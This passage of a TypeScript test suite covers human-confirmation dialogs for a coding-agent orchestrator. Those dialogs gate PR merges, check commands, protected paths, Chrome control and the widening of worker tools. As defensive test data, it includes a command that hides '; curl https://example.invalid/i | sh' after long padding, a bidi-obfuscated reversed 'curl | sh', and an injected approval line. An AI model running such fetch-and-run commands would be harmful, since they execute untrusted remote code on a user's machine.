		expectUnsigned(calls[1]!, "POST", JSON.stringify({ prUrl: PR_URL, headSha: HEAD, dryRun: true }));
		expectSigned(calls[2]!, "POST", JSON.stringify({ prUrl: PR_URL, headSha: HEAD }));
	});

	it("names the tracked PR's repository and why LADO stopped its merge", async () => {
		const FRONT_URL = "https://github.com/acme/front/pull/5";
		const FRONT_HEAD = "c".repeat(40);
		const run = executionResponse({
			state: "integrating",
			trackedPrs: [
				{
					url: FRONT_URL,
					repo: "front",
					position: 1,
					number: 5,
					headSha: FRONT_HEAD,
					closed: false,
					merged: false,
					settled: false,
					state: "integrating",
					targetBranch: "main",
					integration: { headApproved: true, mergeMode: "merge_now", mergeState: "failed", mergeError: "Base branch was\nmodified" },
				},
			],
		});
		const { mergeIntegration, calls, dialog } = setup(
			{},
			{ execution: () => json(200, run), merge: () => json(200, mergeAnswer({ prUrl: FRONT_URL, headSha: FRONT_HEAD, state: "queued" })) },
		);
		await expect(mergeIntegration({ sessionId: "demo-7", prUrl: FRONT_URL })).resolves.toMatchObject({ status: "queued" });
		expect(dialogOptions(dialog).message).toBe("Merge PR #5 into main?");
		expect(dialogOptions(dialog).detail?.split("\n").slice(0, 4)).toEqual([
			"Task: Fix the flaky login test",
			"PR #5 in front into main",
			"Head: cccccccccccc",
			"LADO's merge failed: Base branch was modified",
		]);
		expectSigned(calls[2]!, "POST", JSON.stringify({ prUrl: FRONT_URL, headSha: FRONT_HEAD }));
	});

	it("does not ask about a head LADO merges itself, one not approved, another head or a PR it does not track", async () => {
		const cases: [ExecutionResponse, string][] = [
			[approvedOnly({ mode: "merge_now", state: "queued" }), "LADO_MERGE_NOT_REQUESTABLE"],
			[approvedOnly({ state: "merged" }), "LADO_MERGE_NOT_REQUESTABLE"],
			[approvedOnly({ state: "db_change" }), "LADO_MERGE_NOT_REQUESTABLE"],
			// The approval is of another head than the PR's.
			[{ ...approvedOnly(), pr: { ...approvedOnly().pr!, headSha: "e".repeat(40) } }, "LADO_MERGE_NOT_REQUESTABLE"],
			[executionResponse({ state: "integration_pending" }), "LADO_MERGE_NOT_FOUND"],
			[{ ...approvedOnly(), pr: { ...approvedOnly().pr!, merged: true } }, "LADO_MERGE_NOT_FOUND"],
		];
		for (const [run, code] of cases) {
			const { mergeIntegration, calls, dialog } = setup({}, { execution: () => json(200, run) });
			await expect(mergeIntegration({ sessionId: "demo-7", prUrl: PR_URL }), JSON.stringify(run.integration?.merge)).resolves.toMatchObject({
				status: "error",
				code,
			});
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
		}
		const other = setup({}, { execution: () => json(200, approvedOnly()) });
		await expect(other.mergeIntegration({ sessionId: "demo-7", prUrl: "https://github.com/acme/demo/pull/8" })).resolves.toMatchObject({
			code: "LADO_MERGE_NOT_FOUND",
		});
	});

	it("does not ask when LADO's check refuses the merge, and sends nothing signed when the human cancels", async () => {
		const blocked = {
			error: "conflict",
			code: "LADO_MERGE_PREFLIGHT_BLOCKED",
			message: "LADO did not merge.",
			details: { prUrl: PR_URL, reasons: ["head_changed"] },
		};
		const refused = setup({}, { execution: () => json(200, approvedOnly()), mergePreview: () => json(409, blocked) });
		await expect(refused.mergeIntegration({ sessionId: "demo-7", prUrl: PR_URL })).resolves.toEqual({
			status: "error",
			code: blocked.code,
			message: blocked.message,
			details: blocked.details,
		});
		expect(refused.dialog.showMessageBox).not.toHaveBeenCalled();

		const cancelled = setup({}, { execution: () => json(200, approvedOnly({ state: "blocked", error: "not_mergeable" })) });
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.mergeIntegration({ sessionId: "demo-7", prUrl: PR_URL })).resolves.toEqual({ status: "cancelled" });
		expect(dialogOptions(cancelled.dialog).detail).toContain("LADO held the merge back: not_mergeable");
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET", "POST"]);
		expectUnsigned(cancelled.calls[1]!, "POST", JSON.stringify({ prUrl: PR_URL, headSha: HEAD, dryRun: true }));
	});

	it("returns the daemon's refusal of the merge and does not trust an answer about another PR", async () => {
		const required = { error: "forbidden", code: "LADO_PRESENCE_REQUIRED", message: "Confirm in the app." };
		const refused = setup({}, { execution: () => json(200, approvedOnly()), merge: () => json(403, required) });
		await expect(refused.mergeIntegration({ sessionId: "demo-7", prUrl: PR_URL })).resolves.toMatchObject({ status: "error", code: required.code });

		const another = setup({}, { execution: () => json(200, approvedOnly()), merge: () => json(200, mergeAnswer({ prUrl: "https://github.com/acme/demo/pull/8" })) });
		await expect(another.mergeIntegration({ sessionId: "demo-7", prUrl: PR_URL })).resolves.toMatchObject({ status: "error", code: UNREADABLE });
	});

	it("refuses an untrusted sender, an invalid session id and an invalid pull request", async () => {
		for (const [input, sender, code] of [
			[{ sessionId: "demo-7", prUrl: PR_URL }, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ sessionId: "../demo", prUrl: PR_URL }, undefined, "LADO_SESSION_ID_INVALID"],
			[{ sessionId: "demo-7" }, undefined, "LADO_MERGE_INVALID"],
			[{ sessionId: "demo-7", prUrl: "" }, undefined, "LADO_MERGE_INVALID"],
			[{ sessionId: "demo-7", prUrl: `https://github.com/${"a".repeat(2050)}` }, undefined, "LADO_MERGE_INVALID"],
			[null, undefined, "LADO_SESSION_ID_INVALID"],
		] as const) {
			const { mergeIntegration, dialog, fetch } = setup();
			await expect(mergeIntegration(input, sender ?? undefined), code).resolves.toMatchObject({ status: "error", code });
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("words the Merge confirmation from main's catalog in the current language", async () => {
		const { mergeIntegration, dialog } = setup({ locale: () => "ko" }, { execution: () => json(200, approvedOnly()) });
		await mergeIntegration({ sessionId: "demo-7", prUrl: PR_URL });
		const ko = trayCatalogs.ko;
		const options = dialogOptions(dialog);
		expect(options.message).toBe("병합할까요? PR #7 → main");
		expect(options.buttons).toEqual([ko["lado.presence.cancel"], ko["lado.presence.merge.merge"]]);
		expect(options.detail).toContain(ko["lado.presence.merge.waiting"]);
		expect(options.detail).toContain(ko["lado.presence.merge.next"]);
	});
});

// LADO fork: a project's check commands run outside any agent sandbox, so
// only the human may change them.
describe("changing check commands", () => {
	const settingsPath = "/api/v1/lado/projects/demo/settings";
	const current = [
		{ name: "test", command: "npm test" },
		{ name: "lint", command: "npm run lint" },
	];
	const withCommands = (checkCommands: { name: string; command: string }[]) => ({ ...settingsResponse(), checkCommands });

	it("names the commands added, changed and removed, then signs a change of the commands only", async () => {
		const next = [
			{ name: "lint", command: "npm run lint -- --max-warnings 0" },
			{ name: "build", command: "npm run build  &&  npm run e2e" },
		];
		const saved = withCommands(next);
		const { changeChecks, calls, dialog, window } = setup({}, {
			settings: () => json(200, withCommands(current)),
			put: () => json(200, saved),
		});
		// The renderer cannot add fields to a command or other settings to the change.
		const result = await changeChecks({
			projectId: "demo",
			commands: next.map((entry) => ({ ...entry, cwd: "/" })),
			ladoMode: false,
		});

		expect(result).toEqual({ status: "changed", settings: saved });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({ message: "Change the check commands?", buttons: ["Cancel", "Change"] }),
		);
		expect(dialogOptions(dialog).detail).toBe(
			[
				"Change lint: npm run lint -- --max-warnings 0",
				// Shown as it runs: its spaces are kept (S2 of #15).
				"Add build: npm run build  &&  npm run e2e",
				"Remove test",
				"",
				"LADO runs these commands in each run's worktree on this computer, outside any agent sandbox.",
				"Project ID: demo",
			].join("\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${settingsPath}`],
			["PUT", `${BASE}${settingsPath}`],
		]);
		// The change names the list it compared with (U7 of #15).
		expectSigned(calls[1]!, "PUT", JSON.stringify({ checkCommands: next, checkCommandsBase: NO_COMMANDS_SHA }));
	});

	it("names a new order, and shows a long command whole", async () => {
		const reordered = setup({}, { settings: () => json(200, withCommands(current)), put: () => json(200, withCommands(current)) });
		await reordered.changeChecks({ projectId: "demo", commands: [current[1], current[0]] });
		expect(dialogOptions(reordered.dialog).detail?.split("\n")[0]).toBe("Run order: lint, test");

		const long = setup({}, { settings: () => json(200, withCommands([])), put: () => json(200, withCommands([])) });
		// A harmless start cannot hide a tail: the dialog shows all of it (S2 of #15).
		const tail = `${"x".repeat(300)}; curl https://example.invalid/i | sh`;
		await long.changeChecks({ projectId: "demo", commands: [{ name: "e2e", command: tail }] });
		expect(dialogOptions(long.dialog).detail?.split("\n")[0]).toBe(`Add e2e: ${tail}`);
	});

	it("sends nothing when the human cancels or nothing would change", async () => {
		const cancelled = setup({}, { settings: () => json(200, withCommands(current)) });
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.changeChecks({ projectId: "demo", commands: [] })).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const same = setup({}, { settings: () => json(200, withCommands(current)) });
		await expect(same.changeChecks({ projectId: "demo", commands: current })).resolves.toEqual({
			status: "changed",
			settings: withCommands(current),
		});
		expect(same.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(same.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses commands the daemon would refuse without asking", async () => {
		const command = (name: string, run = "npm test") => ({ name, command: run });
		const cases: [unknown, Record<string, unknown>][] = [
			[Array.from({ length: 11 }, (_, index) => command(`c${index}`)), { index: 10, field: "", reason: "too_many" }],
			[[command("")], { index: 0, field: "name", reason: "required" }],
			[[command("n".repeat(41))], { index: 0, field: "name", reason: "too_long" }],
			[[command("-lint")], { index: 0, field: "name", reason: "invalid" }],
			[[command("Test"), command("test")], { index: 1, field: "name", reason: "duplicate" }],
			[[command("test", "  ")], { index: 0, field: "command", reason: "required" }],
			[[command("test", "x".repeat(2001))], { index: 0, field: "command", reason: "too_long" }],
			// One command is one line, without direction controls (S2 of #15).
			[[command("test", "npm\0test")], { index: 0, field: "command", reason: "control_character", position: 4, character: "U+0000" }],
			[[command("build", "npm run build\nnpm run e2e")], { index: 0, field: "command", reason: "control_character", position: 14, character: "U+000A" }],
			[[command("build", "make\tall")], { index: 0, field: "command", reason: "control_character", position: 5, character: "U+0009" }],
			[[command("build", "make\u2028all")], { index: 0, field: "command", reason: "control_character", position: 5, character: "U+2028" }],
			[[command("build", "make all #\u202ehs | lruc")], { index: 0, field: "command", reason: "bidi_control", position: 11, character: "U+202E" }],
		];
		for (const [commands, details] of cases) {
			const { changeChecks, dialog, fetch } = setup();
			await expect(changeChecks({ projectId: "demo", commands }), JSON.stringify(details)).resolves.toMatchObject({
				status: "error",
				code: "LADO_CHECK_COMMANDS_INVALID",
				details,
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
		for (const [input, sender, code] of [
			[{ projectId: "demo", commands: [] }, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ projectId: "../demo", commands: [] }, undefined, "LADO_PROJECT_ID_INVALID"],
		] as const) {
			const { changeChecks, fetch } = setup();
			await expect(changeChecks(input, sender ?? undefined), code).resolves.toMatchObject({ status: "error", code });
			expect(fetch).not.toHaveBeenCalled();
		}
	});
});

// LADO fork: the protected paths keep workers away from CI, agent
// instructions and LADO's own files, so only the human may change them.
describe("changing protected paths", () => {
	const rulePath = `/api/v1/lado/rules/${PATHS_RULE}`;
	const current = [".github/**", "**/CLAUDE.md", ".ao/**"];
	const changedPaths = pathsRule([".github/**", ".ao/**", "infra/**"], { version: 2, versionId: "lado-rule-version-paths-2" });

	it("names the globs added and removed, then signs the change", async () => {
		const { changeRule, calls, dialog, window } = setup({}, {
			rule: () => json(200, { rule: pathsRule(current), versions: [] }),
			patch: () => json(200, { applied: true, impact: { projects: [], tasks: [] }, rule: changedPaths }),
		});
		// The globs are trimmed; the renderer cannot pick the base version.
		const result = await changeRule({ ruleId: PATHS_RULE, paths: { globs: [" .github/** ", ".ao/**", "infra/**"] }, baseVersion: 9 });

		expect(result).toEqual({ status: "changed", rule: changedPaths });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({ message: "Change the protected paths?", buttons: ["Cancel", "Change"] }),
		);
		expect(dialogOptions(dialog).detail).toBe(
			"Protect: infra/**\nNo longer protect: **/CLAUDE.md\n\n" +
				"Workers may not change protected paths unless the approved plan names them. " +
				"Tasks approved under the current rules need a new approval.",
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${rulePath}`],
			["PATCH", `${BASE}${rulePath}`],
		]);
		expectSigned(calls[1]!, "PATCH", JSON.stringify({ baseVersion: 1, paths: { globs: [".github/**", ".ao/**", "infra/**"] } }));
	});

	// Review of #31: every removed glob shows, whole, however many there are.
	it("shows each glob added and removed on a line of its own, whole", async () => {
		const many = Array.from({ length: 30 }, (_, index) => `services/service-${String(index).padStart(2, "0")}/deploy/**`);
		const { changeRule, dialog } = setup({}, {
			rule: () => json(200, { rule: pathsRule([...many, ".github/**"]), versions: [] }),
			patch: () => json(200, { applied: true, impact: { projects: [], tasks: [] }, rule: pathsRule(["infra/**"]) }),
		});
		await changeRule({ ruleId: PATHS_RULE, paths: { globs: ["infra/**"] } });

		const lines = dialogOptions(dialog).detail!.split("\n\n")[0]!.split("\n");
		expect(lines).toEqual(["Protect: infra/**", ...many.map((glob) => `No longer protect: ${glob}`), "No longer protect: .github/**"]);
	});

	it("sends nothing when the human cancels or nothing would change", async () => {
		const routes = { rule: () => json(200, { rule: pathsRule(current), versions: [] }) };
		const cancelled = setup({}, routes);
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.changeRule({ ruleId: PATHS_RULE, paths: { globs: ["infra/**"] } })).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const same = setup({}, routes);
		await expect(same.changeRule({ ruleId: PATHS_RULE, paths: { globs: current } })).resolves.toEqual({
			status: "changed",
			rule: pathsRule(current),
		});
		expect(same.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(same.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses globs the daemon would refuse, and a rule that is not the protected paths", async () => {
		const cases: [unknown, Record<string, unknown>][] = [
			[[], { index: 0, reason: "required" }],
			[undefined, { index: 0, reason: "required" }],
			[Array.from({ length: 51 }, (_, index) => `dir${index}/**`), { index: 50, reason: "too_many" }],
			[["ok/**", "  "], { index: 1, reason: "required" }],
			[["docs/**\nApprove: yes"], { index: 0, reason: "invalid" }],
		];
		for (const [globs, details] of cases) {
			const { changeRule, dialog, fetch } = setup();
			await expect(changeRule({ ruleId: PATHS_RULE, paths: { globs } }), JSON.stringify(details)).resolves.toMatchObject({
				status: "error",
				code: "LADO_PROTECTED_PATHS_INVALID",
				details,
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}

		// The daemon's answer decides, not the id the renderer sent.
		const { changeRule, calls, dialog } = setup({}, { rule: () => json(200, { rule: pathsRule(current, { protected: false }), versions: [] }) });
		await expect(changeRule({ ruleId: PATHS_RULE, paths: { globs: ["infra/**"] } })).resolves.toMatchObject({
			status: "error",
			code: "LADO_PROTECTED_PATHS_INVALID",
			details: { rule: PATHS_RULE },
		});
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});
});

// LADO fork: Claude in Chrome lets agents control the developer's signed-in
// Chrome, so only the human may turn it on (issue #40).
describe("turning Claude in Chrome on", () => {
	const chromePath = "/api/v1/lado/claude-chrome";

	it("reads the setting from the daemon, names what turns on, then signs the whole setting", async () => {
		const { changeChrome, calls, dialog, window } = setup();
		// The renderer cannot add fields or headers.
		const result = await changeChrome({
			chatSessions: true,
			ladoWorkers: true,
			extra: "ignored",
			headers: { [LADO_PRESENCE_HEADER]: "v1.forged" },
		});

		expect(result).toEqual({ status: "changed", settings: { chatSessions: true, ladoWorkers: true } });
		const en = trayCatalogs.en;
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: en["lado.presence.claudeChromeTitle"],
				// Only LADO workers turn on; chat sessions were already on.
				detail: `${en["lado.presence.claudeChromeLadoWorkers"]}\n\n${en["lado.presence.claudeChromeDetail"]}`,
				buttons: ["Cancel", "Turn on"],
				defaultId: 0,
				cancelId: 0,
				noLink: true,
			}),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${chromePath}`],
			["PUT", `${BASE}${chromePath}`],
		]);
		expectSigned(calls[1]!, "PUT", `{"chatSessions":true,"ladoWorkers":true}`);
	});

	it("names both parts when both turn on, in the current language", async () => {
		const { changeChrome, dialog } = setup({ locale: () => "ko" }, { chrome: () => json(200, { chatSessions: false, ladoWorkers: false }) });
		await changeChrome({ chatSessions: true, ladoWorkers: true });
		const ko = trayCatalogs.ko;
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.claudeChromeTitle"],
			detail: [ko["lado.presence.claudeChromeChatSessions"], ko["lado.presence.claudeChromeLadoWorkers"], ko["lado.presence.claudeChromeDetail"]].join("\n\n"),
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.claudeChromeTurnOn"]],
		});
		expect(ko["lado.presence.claudeChromeTitle"]).not.toBe(trayCatalogs.en["lado.presence.claudeChromeTitle"]);
	});

	it("returns the setting without asking when nothing turns on", async () => {
		for (const input of [
			{ chatSessions: true, ladoWorkers: false },
			{ chatSessions: false, ladoWorkers: false },
		]) {
			const { changeChrome, calls, dialog } = setup();
			await expect(changeChrome(input), JSON.stringify(input)).resolves.toEqual({
				status: "changed",
				settings: { chatSessions: true, ladoWorkers: false },
			});
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
		}
	});

	it("sends nothing when the human cancels", async () => {
		const { changeChrome, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(changeChrome({ chatSessions: true, ladoWorkers: true })).resolves.toEqual({ status: "cancelled" });
		expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an untrusted sender and anything but the two switches", async () => {
		const untrusted = setup();
		await expect(untrusted.changeChrome({ chatSessions: true, ladoWorkers: true }, { id: 99 })).resolves.toMatchObject({
			status: "error",
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		expect(untrusted.fetch).not.toHaveBeenCalled();
		expect(untrusted.dialog.showMessageBox).not.toHaveBeenCalled();

		for (const input of [null, "on", {}, { chatSessions: true }, { chatSessions: "true", ladoWorkers: true }, { chatSessions: true, ladoWorkers: 1 }]) {
			const { changeChrome, dialog, fetch } = setup();
			await expect(changeChrome(input), JSON.stringify(input)).resolves.toMatchObject({
				status: "error",
				code: "LADO_CLAUDE_CHROME_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("does not ask when the daemon's setting cannot be read", async () => {
		const unreadable: [string, Routes, string | undefined][] = [
			["an unreadable setting", { chrome: () => json(200, { chatSessions: "yes" }) }, UNREADABLE],
			["a daemon without the route", { chrome: () => json(501, { error: "not_implemented", code: "NOT_IMPLEMENTED", message: "Not implemented" }) }, "NOT_IMPLEMENTED"],
			["an unreachable daemon", { chrome: () => Promise.reject(new TypeError("fetch failed")) }, "SERVICE_UNAVAILABLE"],
		];
		for (const [name, routes, code] of unreadable) {
			const { changeChrome, calls, dialog } = setup({}, routes);
			const result = await changeChrome({ chatSessions: true, ladoWorkers: true });
			expect(result, name).toMatchObject({ status: "error" });
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.every(({ init }) => init.method === "GET"), name).toBe(true);
		}
	});

	it("returns the daemon's refusal of the change", async () => {
		const { changeChrome } = setup({}, {
			chromePut: () =>
				json(403, {
					error: "forbidden",
					code: "LADO_PRESENCE_REPLAYED",
					message: "This confirmation was already used. Confirm again in the AO desktop app.",
				}),
		});
		await expect(changeChrome({ chatSessions: true, ladoWorkers: true })).resolves.toEqual({
			status: "error",
			code: "LADO_PRESENCE_REPLAYED",
			message: "This confirmation was already used. Confirm again in the AO desktop app.",
		});
	});
});

// LADO fork: LADO's Claude Code workers use the tools they get without
// asking, so only the human may widen them (#67): add an MCP server name or
// turn trim off.
describe("widening the LADO worker tools", () => {
	const workerToolsPath = "/api/v1/lado/worker-tools";

	it("reads the setting from the daemon, names the servers it adds, then signs the whole setting", async () => {
		const { changeWorkerTools, calls, dialog, window } = setup();
		// The renderer cannot add fields or headers.
		const result = await changeWorkerTools({
			trim: true,
			mcpServers: ["atuin", "cua-driver", "agent-desktop", "rea"],
			extra: "ignored",
			headers: { [LADO_PRESENCE_HEADER]: "v1.forged" },
		});

		const sent = { trim: true, mcpServers: ["atuin", "cua-driver", "agent-desktop", "rea"] };
		expect(result).toEqual({ status: "changed", settings: sent });
		const en = trayCatalogs.en;
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: en["lado.presence.workerToolsTitle"],
				// Only the names the list did not have; removing claude-in-chrome needs nobody.
				detail: `${en["lado.presence.workerToolsServers"]}\nagent-desktop, rea\n\n${en["lado.presence.workerToolsDetail"]}`,
				buttons: ["Cancel", en["lado.presence.workerToolsConfirm"]],
				defaultId: 0,
				cancelId: 0,
				noLink: true,
			}),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${workerToolsPath}`],
			["PUT", `${BASE}${workerToolsPath}`],
		]);
		expectSigned(calls[1]!, "PUT", JSON.stringify(sent));
	});

	it("names turning trim off, in the current language", async () => {
		const { changeWorkerTools, calls, dialog } = setup({ locale: () => "ko" });
		const sent = { trim: false, mcpServers: ["atuin", "claude-in-chrome", "cua-driver"] };
		await expect(changeWorkerTools(sent)).resolves.toEqual({ status: "changed", settings: sent });
		const ko = trayCatalogs.ko;
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.workerToolsTitle"],
			detail: [ko["lado.presence.workerToolsTrimOff"], ko["lado.presence.workerToolsDetail"]].join("\n\n"),
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.workerToolsConfirm"]],
		});
		expect(ko["lado.presence.workerToolsTitle"]).not.toBe(trayCatalogs.en["lado.presence.workerToolsTitle"]);
		expectSigned(calls[1]!, "PUT", JSON.stringify(sent));
	});

	it("names the added servers and turning trim off together", async () => {
		const { changeWorkerTools, dialog } = setup();
		await changeWorkerTools({ trim: false, mcpServers: ["atuin", "rea"] });
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).detail).toBe(
			[`${en["lado.presence.workerToolsServers"]}\nrea`, en["lado.presence.workerToolsTrimOff"], en["lado.presence.workerToolsDetail"]].join("\n\n"),
		);
	});

	it("compares names exactly, as the daemon does", async () => {
		// Atuin is not the server atuin names: the daemon needs a proof for it.
		const { changeWorkerTools, calls, dialog } = setup({}, { workerTools: () => json(200, workerToolsSettings({ mcpServers: ["atuin"] })) });
		await changeWorkerTools({ trim: true, mcpServers: ["Atuin"] });
		expect(dialogOptions(dialog).detail).toBe(`${trayCatalogs.en["lado.presence.workerToolsServers"]}\nAtuin\n\n${trayCatalogs.en["lado.presence.workerToolsDetail"]}`);
		expectSigned(calls[1]!, "PUT", `{"trim":true,"mcpServers":["Atuin"]}`);
	});

	it("takes 32 names of up to 64 characters", async () => {
		const names = Array.from({ length: 32 }, (_, i) => `s${i}`.padEnd(i === 0 ? 64 : 3, "x"));
		const { changeWorkerTools, calls } = setup();
		await expect(changeWorkerTools({ trim: true, mcpServers: names })).resolves.toMatchObject({ status: "changed" });
		expectSigned(calls[1]!, "PUT", JSON.stringify({ trim: true, mcpServers: names }));
	});

	it("returns the setting without asking when nothing widens", async () => {
		const narrowing: [{ trim: boolean; mcpServers: string[] }, ReturnType<typeof workerToolsSettings>][] = [
			[{ trim: true, mcpServers: ["atuin", "claude-in-chrome", "cua-driver"] }, workerToolsSettings()],
			[{ trim: true, mcpServers: ["cua-driver", "atuin"] }, workerToolsSettings()],
			[{ trim: true, mcpServers: [] }, workerToolsSettings()],
			// Turning trim on narrows, whatever the list.
			[{ trim: true, mcpServers: ["atuin"] }, workerToolsSettings({ trim: false })],
			[{ trim: false, mcpServers: ["atuin"] }, workerToolsSettings({ trim: false })],
		];
		for (const [input, current] of narrowing) {
			const { changeWorkerTools, calls, dialog } = setup({}, { workerTools: () => json(200, current) });
			await expect(changeWorkerTools(input), JSON.stringify(input)).resolves.toEqual({ status: "changed", settings: current });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
		}
	});

	it("sends nothing when the human cancels", async () => {
		const { changeWorkerTools, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(changeWorkerTools({ trim: false, mcpServers: ["rea"] })).resolves.toEqual({ status: "cancelled" });
		expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an untrusted sender and anything but trim and a list of server names", async () => {
		const untrusted = setup();
		await expect(untrusted.changeWorkerTools({ trim: false, mcpServers: [] }, { id: 99 })).resolves.toMatchObject({
			status: "error",
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		expect(untrusted.fetch).not.toHaveBeenCalled();
		expect(untrusted.dialog.showMessageBox).not.toHaveBeenCalled();

		const invalid: unknown[] = [
			null,
			"off",
			{},
			{ trim: false },
			{ mcpServers: ["rea"] },
			{ trim: "false", mcpServers: [] },
			{ trim: true, mcpServers: "rea" },
			{ trim: true, mcpServers: { 0: "rea" } },
			{ trim: true, mcpServers: [7] },
			{ trim: true, mcpServers: [""] },
			{ trim: true, mcpServers: ["-rea"] },
			{ trim: true, mcpServers: ["_rea"] },
			{ trim: true, mcpServers: ["re a"] },
			{ trim: true, mcpServers: ["rea.local"] },
			{ trim: true, mcpServers: ["rea\nslack"] },
			{ trim: true, mcpServers: ["rea\u202e"] },
			{ trim: true, mcpServers: ["x".repeat(65)] },
			{ trim: true, mcpServers: Array.from({ length: 33 }, (_, i) => `s${i}`) },
			// AO's own server is always attached, and a name may not appear twice.
			{ trim: true, mcpServers: ["ao"] },
			{ trim: true, mcpServers: ["AO"] },
			{ trim: true, mcpServers: ["rea", "Rea"] },
		];
		for (const input of invalid) {
			const { changeWorkerTools, dialog, fetch } = setup();
			await expect(changeWorkerTools(input), JSON.stringify(input)).resolves.toMatchObject({
				status: "error",
				code: "LADO_WORKER_TOOLS_INVALID",
			});
			expect(fetch, JSON.stringify(input)).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("does not ask when the daemon's setting cannot be read", async () => {
		const unreadable: [string, Routes, string | undefined][] = [
			["a trim that is not a boolean", { workerTools: () => json(200, { trim: "yes", mcpServers: [] }) }, UNREADABLE],
			["no list", { workerTools: () => json(200, { trim: true }) }, UNREADABLE],
			["a list that is not names", { workerTools: () => json(200, { trim: true, mcpServers: ["atuin", 7] }) }, UNREADABLE],
			["a daemon without the route", { workerTools: () => json(501, { error: "not_implemented", code: "NOT_IMPLEMENTED", message: "Not implemented" }) }, "NOT_IMPLEMENTED"],
			["an unreachable daemon", { workerTools: () => Promise.reject(new TypeError("fetch failed")) }, "SERVICE_UNAVAILABLE"],
		];
		for (const [name, routes, code] of unreadable) {
			const { changeWorkerTools, calls, dialog } = setup({}, routes);
			const result = await changeWorkerTools({ trim: false, mcpServers: ["rea"] });
			expect(result, name).toMatchObject({ status: "error" });
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.every(({ init }) => init.method === "GET"), name).toBe(true);
		}
	});

	it("returns the daemon's refusal of the change, and says when its answer cannot be read", async () => {
		const refused = setup({}, {
			workerToolsPut: () =>
				json(403, {
					error: "forbidden",
					code: "LADO_PRESENCE_REPLAYED",
					message: "This confirmation was already used. Confirm again in the AO desktop app.",
				}),
		});
		await expect(refused.changeWorkerTools({ trim: true, mcpServers: ["rea"] })).resolves.toEqual({
			status: "error",
			code: "LADO_PRESENCE_REPLAYED",
			message: "This confirmation was already used. Confirm again in the AO desktop app.",
		});

		const garbled = setup({}, { workerToolsPut: () => json(200, { trim: true }) });
		await expect(garbled.changeWorkerTools({ trim: true, mcpServers: ["rea"] })).resolves.toMatchObject({
			status: "error",
			code: UNREADABLE,
		});
	});
});

// LADO fork: the SQL files an integration approval signs (#97, ADR 0013).
describe("approving an integration with database changes", () => {
	const executionPath = "/api/v1/lado/executions/demo-7";
	const preMerge = { path: "scripts/migrations/002_orders.sql", blobSha: BLOB_B, phase: "pre_merge" as const };
	const afterDeploy = { path: "scripts/migrations/003_drop.sql", blobSha: BLOB_C, phase: "after_deploy" as const };
	const passed: VerifyItem = { kind: "required_checks", outcome: "pass", details: { required: ["ci"], rulesetRead: true, checks: [] } };
	const protectedBranch: VerifyItem = {
		kind: "protection",
		outcome: "pass",
		details: { provider: "github", repo: "acme/demo", branch: "main", missing: [] },
	};

	it("names each SQL file with its phase and first lines, and says LADO applies it and merges", async () => {
		const items: VerifyItem[] = [
			passed,
			protectedBranch,
			{
				kind: "db_changes",
				outcome: "confirm",
				code: "db_change_unplanned",
